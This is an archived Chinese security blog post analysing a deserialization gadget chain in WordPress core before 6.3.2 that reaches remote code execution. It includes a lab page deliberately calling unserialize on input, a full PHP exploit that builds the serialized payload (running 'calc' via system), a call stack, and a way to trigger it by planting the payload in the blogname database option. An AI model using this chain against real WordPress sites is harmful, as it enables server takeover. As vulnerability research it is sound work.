---
title: WordPress＜6.3.2 __toString 反序列化链分析
author: Bmth
blog_name: Bmth's blog
blog_url: http://www.bmth666.cn/
source_url: http://www.bmth666.cn/2023/11/03/WordPress%EF%BC%9C6-3-2-toString-%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96%E9%93%BE%E5%88%86%E6%9E%90
published_at: '2023-11-03'
archived_at: '2026-12-29'
category: 01-web-security
tags: []
summary: 环境搭建我这里使用phpstudy搭建的 WordPress 环境，官网下载 6.3.1 版本，https://wordpress.org/download/releases/ 注意在安装的时候会自动更新到wordpress最新版本，需要禁止自动更新
  在填完数据库信息，点下一步之后会生成 wp-config.php 文...
license: 版权归原作者所有
content_hash: sha256:ea5b940a96860790ac472a54852704c19305f405769ae727f421f2712b107d5c
---

> **原文标题**：WordPress＜6.3.2 __toString 反序列化链分析
> **作者 / 博客**：Bmth（[Bmth's blog](http://www.bmth666.cn/)）
> **原文链接**：<http://www.bmth666.cn/2023/11/03/WordPress%EF%BC%9C6-3-2-toString-%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96%E9%93%BE%E5%88%86%E6%9E%90>
> **发布日期**：2023-11-03 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![](./images/01.webp)

## 环境搭建

我这里使用phpstudy搭建的 WordPress 环境，官网下载 6.3.1 版本，<https://wordpress.org/download/releases/>

注意在安装的时候会自动更新到wordpress最新版本，需要禁止自动更新

在填完数据库信息，点下一步之后会生成 wp-config.php 文件，这个时候在 wp-config.php 文件中添加如下代码即可：

```php
define( 'WP_AUTO_UPDATE_CORE', false );
```

![](./images/02.webp)

创建漏洞点，需要包含`wp-load.php`，然后调用`wp()`函数初始化

```php
<?php

require_once __DIR__ . '/wp-load.php';

// Set up the WordPress query.
wp();

$a = unserialize('...');

echo $a;
```

## 漏洞分析

`wp-includes/class-wp-theme.php`

![](./images/03.webp)

通过`__toString`会调用到它的 display 方法

![](./images/04.webp)

跟进到 get 方法

![](./images/05.webp)

如果实现了 ArrayAccess 接口，即数组式访问，那么在执行`$this->headers[ $header ]`时会调用 offsetGet 方法

### ArrayAccess接口的妙用

这里找到`wp-includes/class-wp-block-list.php`

![](./images/06.webp)

进行实例化 WP_Block 类，参数都是可控的，跟进到它的`__construct`方法
`wp-includes/class-wp-block.php`

![](./images/07.webp)

调用到`WP_Block_Type_Registry`的 get_registered 方法，并且这里`$this->name`可控
`wp-includes/class-wp-block-type-registry.php`

![](./images/08.webp)

又是一个执行 offsetGet 的操作，区别是这一次数组索引是可控的

再次看到 WP_Theme 类，该类也实现了 ArrayAccess 接口
`wp-includes/class-wp-theme.php`

![](./images/09.webp)

当`$offset`为 Parent Theme 的时候，调用

```php
return $this->parent() ? $this->parent()->get( 'Name' ) : '';
```

![](./images/10.webp)

这里会调用`$this->parent`该对象的 get 方法

### get方法到RCE

找到`wp-includes/Requests/src/Session.php`的get方法

![](./images/11.webp)

跟进到 request 方法

![](./images/12.webp)

跟进 merge_request 方法

![](./images/13.webp)

我们的`$request`内容可控

```php
return Requests::request($request['url'], $request['headers'], $request['data'], $type, $request['options']);
```

走到`wp-includes/Requests/src/Requests.php`

![](./images/14.webp)

我们设置`$options['hooks']`为 Hooks 类，那么就会调用它的dispatch方法

`wp-includes/Requests/src/Hooks.php`

```php
public function dispatch($hook, $parameters = []) {
	if (is_string($hook) === false) {
		throw InvalidArgument::create(1, '$hook', 'string', gettype($hook));
	}

	// Check strictly against array, as Array* objects don't work in combination with `call_user_func_array()`.
	if (is_array($parameters) === false) {
		throw InvalidArgument::create(2, '$parameters', 'array', gettype($parameters));
	}

	if (empty($this->hooks[$hook])) {
		return false;
	}

	if (!empty($parameters)) {
		// Strip potential keys from the array to prevent them being interpreted as parameter names in PHP 8.0.
		$parameters = array_values($parameters);
	}

	ksort($this->hooks[$hook]);

	foreach ($this->hooks[$hook] as $priority => $hooked) {
		foreach ($hooked as $callback) {
			$callback(...$parameters);
		}
	}

	return true;
}
```

这里引用了可变函数的概念：<https://www.php.net/manual/zh/functions.variable-functions.php>
如果一个变量名后有圆括号，PHP 将寻找与变量的值同名的函数，并且尝试执行它。可变函数可以用来实现包括回调函数，函数表在内的一些用途

即：

![](./images/15.webp)

我们可以递归调用一次`Hooks::dispatch()`方法，变成了：

```php
$options['hooks']->dispatch($url, $headers, &$data, &$type, &$options])
```

又由于该方法只需要两个参数，那么`$data`、`$type`、和`$options`将不被使用

![](./images/16.webp)

最后通过`$callback(...$parameters);`可变长参数实现RCE

## 漏洞利用

最后实现的exp：

```php
<?php

namespace WpOrg\Requests
{
    class Session
    {
        public $url;
        public $headers;
        public $options;

        public function __construct($url, $headers, $options)
        {
            $this->url = $url;
            $this->headers = $headers;
            $this->options = $options;
        }
    }

    class Hooks
    {
        public $hooks;

        public function __construct($hooks)
        {
            $this->hooks = $hooks;
        }
    }
}

namespace {
    use WpOrg\Requests\Hooks;
    use WpOrg\Requests\Session;

    final class WP_Block_Type_Registry
    {
        public $registered_block_types;

        public function __construct($registered_block_types)
        {
            $this->registered_block_types = $registered_block_types;
        }
    }

    class WP_Block_List
    {
        public $blocks;
        public $registry;

        public function __construct($blocks, $registry)
        {
            $this->blocks = $blocks;
            $this->registry = $registry;
        }
    }

    final class WP_Theme
    {
        public $headers;
        public $parent;

        public function __construct($headers = null, $parent = null)
        {
            $this->headers = $headers;
            $this->parent = $parent;
        }
    }

    $blocks = array(
        'Name' => array(
            'blockName' => 'Parent Theme'
        )
    );
    $hooks_recurse_once = new Hooks(
        array(
            'http://p:0/Name' => array(
                array('system')
            )
        )
    );
    $hooks = new Hooks(
        array(
            'requests.before_request' => array(
                array(
                    array(
                        $hooks_recurse_once,
                        'dispatch'
                    )
                )
            )
        )
    );

    $parent = new Session('http://p:0', array("calc"), array('hooks' => $hooks));
    $registered_block_types = new WP_Theme(null, $parent);
    $registry = new WP_Block_Type_Registry($registered_block_types);
    $headers = new WP_Block_List($blocks, $registry);

    echo serialize(new WP_Theme($headers));
}
```

调用栈如下：

```
Hooks.php:93, WpOrg\Requests\Hooks->dispatch()
Hooks.php:93, WpOrg\Requests\Hooks->dispatch()
Requests.php:455, WpOrg\Requests\Requests::request()
Session.php:232, WpOrg\Requests\Session->request()
Session.php:159, WpOrg\Requests\Session->get()
class-wp-theme.php:702, WP_Theme->offsetGet()
class-wp-block-type-registry.php:145, WP_Block_Type_Registry->get_registered()
class-wp-block.php:130, WP_Block->__construct()
class-wp-block-list.php:96, WP_Block_List->offsetGet()
class-wp-theme.php:833, WP_Theme->get()
class-wp-theme.php:851, WP_Theme->display()
class-wp-theme.php:513, WP_Theme->__toString()
```

后续的利用方式找到了当年一篇有意思的文章：[WordPress < 3.6.1 PHP Object Injection](https://wooyun.js.org/drops/WordPress%20.%203.6.1%20PHP%20%E5%AF%B9%E8%B1%A1%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html)

![](./images/17.webp)

简单来说就是获取数据库中的 metadata 时，会调用`maybe_unserialize`对数据处理，如果通过 insert、update 将数据写入到数据库中，或者能够控制数据库，就会执行反序列化操作

![](./images/18.webp)

我们通过数据库修改在前台会显示的内容为我们的payload，即会调用`__toString`方法，这里我修改的为 wp_options 表中blogname的value

访问首页，成功RCE

![](./images/19.webp)

参考：
[WordPress Core RCE Gadget 分析](https://exp10it.cn/2023/10/wordpress-core-rce-gadget-%E5%88%86%E6%9E%90/)
[Finding A RCE Gadget Chain In WordPress Core](https://wpscan.com/blog/finding-a-rce-gadget-chain-in-wordpress-core/)
<https://github.com/ambionics/phpggc/blob/master/gadgetchains/WordPress/RCE/1/chain.php>
